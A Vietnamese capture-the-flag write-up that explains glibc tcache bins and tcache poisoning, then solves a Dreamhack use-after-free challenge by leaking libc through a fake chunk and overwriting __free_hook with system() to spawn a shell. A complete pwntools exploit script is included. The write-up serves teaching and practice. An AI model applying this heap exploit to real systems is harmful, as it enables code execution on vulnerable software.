## Tcache bins

Cấu trúc một chunk trong tcache bins như sau:

<img width="1650" height="882" alt="image" src="https://github.com/user-attachments/assets/90cf3bd1-8fed-4f93-8335-dda4a59e8463" />

Khi free một chunk vào tcache bins thì 0x10 BYTES của content sẽ bị ghi đè thành các dữ liệu sau:

- `fd`: con trỏ đến chunk tiếp theo trong danh sách
- `key`: giá trị để kiểm tra double free

## Tcache poisoning

Tcache poisoning chỉ thường được dùng khi ta có lỗ hổng Use-After-Free.

Nếu như ta ghi đè được con trỏ `fd` bằng một địa chỉ khác thì sẽ tạo ra một fake chunk trong danh sách.

<img width="705" height="445" alt="Screenshot 2026-12-18 102826" src="https://github.com/user-attachments/assets/7ccc6b8a-f11a-47fa-a5bc-19b8bea95b53" />

Như trong danh sách trên thì con trỏ `fd` đã bị ghi đè bằng một địa chỉ binary.

Bây giờ thì `malloc()` để lấy chunk trên đầu ra:

<img width="650" height="282" alt="image" src="https://github.com/user-attachments/assets/2cb698aa-4197-4893-b41e-b1a8012a423e" />

Lúc này chunk còn lại duy nhất là `data_start` và nếu ta `malloc()` tiếp thì chunk đó sẽ bị lấy ra làm vùng nhớ ta thao tác được.

Kĩ thuật tcache poisoning này cho phép ta ghi đè hoặc leak bất kì dữ liệu nào, miễn là địa chỉ đưa vào hợp lệ. 

*Lưu ý*: Ảnh trên chỉ minh họa kĩ thuật tcache poisoning trên libc-2.27. Tức ở các phiên bản libc mới hơn có thể chứa safe-linking hay các cơ chế bảo mật khác. 

# Challenge Dreamhack 

Dreamhack: [Tcache Poisoning](https://dreamhack.io/wargame/challenges/358)

## Tổng quan

- File binary: tcache_poison
- libc: libc-2.27.so
- Architecture: x86-64
- Vulnerable: Use-After-Free

### Mitigation

<img width="685" height="215" alt="image" src="https://github.com/user-attachments/assets/034829a1-eba8-4a6d-9649-d6e5869ac418" />

## IDA

main:

<img width="850" height="702" alt="image" src="https://github.com/user-attachments/assets/276e0cc5-c8bf-4df9-8e46-cc61820ed865" />

Chương trình cho phép nhập lựa chọn để thực hiện:

1. malloc và nhập vào chunk với size tự chọn
2. free chunk
3. in dữ liệu trong chunk
4. chỉnh sửa dữ liệu trong chunk

## Bug detection

<img width="967" height="707" alt="image" src="https://github.com/user-attachments/assets/7ba2aa17-35bf-42b6-95ec-b3e48460d5d8" />

Lỗ hổng Use-After-Free do chương trình không xóa con trỏ đến chunk sau khi free.

## Khai thác

### 1. Leak libc

Lúc này thử tạo và free một chunk trước:

- Script:
```py
p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x18).encode())
p.sendafter(b'Content:',b'1')

p.sendlineafter(b'4. Edit',b'2')
```

Bây giờ đã có một chunk trong tcache bins:

<img width="712" height="442" alt="Screenshot 2026-12-18 111821" src="https://github.com/user-attachments/assets/edb460e2-fe6a-488c-a051-175edba26d6e" />

Con trỏ `fd` hiện có giá trị NULL tức đây là chunk duy nhất trong danh sách.

Để leak được libc thì cần ghi đè lên `fd` một địa chỉ vùng nhớ có chứa địa chỉ libc.

<img width="930" height="257" alt="image" src="https://github.com/user-attachments/assets/61c42560-c75d-48ee-ade8-e17941d91bea" />

Khi chọn một địa chỉ fake chunk thì cần lưu ý về căn chỉnh địa chỉ chia hết cho 0x10 và tránh ghi đè lên địa chỉ cần leak. Ở đây lấy `data_start` làm fake chunk.

- Script:
```py
data_start=0x601000
p.sendlineafter(b'4. Edit',b'4')
p.sendafter(b'Edit chunk:',p64(data_start))
```

Sau khi ghi đè `fd` bằng địa chỉ fake chunk:

<img width="717" height="286" alt="image" src="https://github.com/user-attachments/assets/eb0607e8-0743-4c6c-bd94-dcd0b3ced6f0" />

Lúc này ta có 2 chunk 0x20 trong tcache bins. malloc chunk đầu ra để đẩy fake chunk lên và malloc lần 2 để truy cập được fake chunk và ghi đè.
Sau đó nối chuỗi đến địa chỉ libc để leak.

- Script:
```py
p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x18).encode())
p.sendafter(b'Content:',b'A')

p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x18).encode())
p.sendafter(b'Content:',b'A'*0x10)
```

<img width="942" height="268" alt="image" src="https://github.com/user-attachments/assets/e91f0071-5e10-4470-a4f8-a8aca8171025" />

Bây giờ chỉ cần chọn lệnh in để leak được libc.

-Script:
```py
p.sendlineafter(b'4. Edit',b'3')
p.recvuntil(b'A'*0x10)
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-0x3ec760
log.info('libc.address: '+hex(libc.address))
```

<br>

### 2. __free_hook overwrite

Cũng như lúc leak libc, ta cũng tạo fake chunk đến `__free_hook` và thực hiện malloc để ghi đè vào đó.

- Script:

malloc và free chunk:
```py
p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x28).encode())
p.sendafter(b'Content:',b'A'*0x10)
p.sendlineafter(b'4. Edit',b'2')
```

Overwrite `fd` thành `__free_hook`:
```py
p.sendlineafter(b'4. Edit',b'4')
p.sendafter(b'Edit chunk:',p64(libc.sym['__free_hook']))
```

<img width="768" height="307" alt="image" src="https://github.com/user-attachments/assets/37d52c29-0590-4865-8433-36c86cd00580" />

<br><br>

Sau đó malloc rồi ghi đè `system()` lên `__free_hook`:
```py
p.sendlineafter(b'4. Edit',b'1')      //malloc lần 1
p.sendlineafter(b'Size:',str(0x28).encode())
p.sendafter(b'Content:',b'A')

p.sendlineafter(b'4. Edit',b'1')      //malloc lần 2
p.sendlineafter(b'Size:',str(0x28).encode())
p.sendafter(b'Content:',p64(libc.sym['system']))
```

<img width="752" height="145" alt="image" src="https://github.com/user-attachments/assets/7b6834f3-f88f-4104-a80d-e4818be70f54" />

<br><br>

Bây giờ vùng nhớ chứa `/bin/sh` để làm tham số cho system:
```py
p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x38).encode())
p.sendafter(b'Content:',b'/bin/sh\0')
```
Free để thực thi `__free_hook`:
```py
p.sendlineafter(b'4. Edit',b'2')
```

## Result

<img width="955" height="1045" alt="image" src="https://github.com/user-attachments/assets/c8ba743e-7fd3-4789-b4fa-3b5584a32cc1" />

# Full script:

```py
#!/usr/bin/env python3
from pwn import *
exe = ELF("./tcache_poison_patched")
libc = ELF("./libc-2.27.so")
ld = ELF("./ld-2.27.so")
context.binary = exe
p=process(exe.path)

#LIBC LEAK
p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x18).encode())
p.sendafter(b'Content:',b'1')

p.sendlineafter(b'4. Edit',b'2')

data_start=0x601000
p.sendlineafter(b'4. Edit',b'4')
p.sendafter(b'Edit chunk:',p64(data_start))

p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x18).encode())
p.sendafter(b'Content:',b'A')

p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x18).encode())
p.sendafter(b'Content:',b'A'*0x10)

p.sendlineafter(b'4. Edit',b'3')
p.recvuntil(b'A'*0x10)
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-0x3ec760
log.info('libc.address: '+hex(libc.address))

# __FREE_HOOK OVERWRITE
p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x28).encode())
p.sendafter(b'Content:',b'A'*0x10)
p.sendlineafter(b'4. Edit',b'2')

p.sendlineafter(b'4. Edit',b'4')
p.sendafter(b'Edit chunk:',p64(libc.sym['__free_hook']))

p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x28).encode())
p.sendafter(b'Content:',b'A')

p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x28).encode())
p.sendafter(b'Content:',p64(libc.sym['system']))

p.sendlineafter(b'4. Edit',b'1')
p.sendlineafter(b'Size:',str(0x38).encode())
p.sendafter(b'Content:',b'/bin/sh\0')

p.sendlineafter(b'4. Edit',b'2')

p.interactive()
```



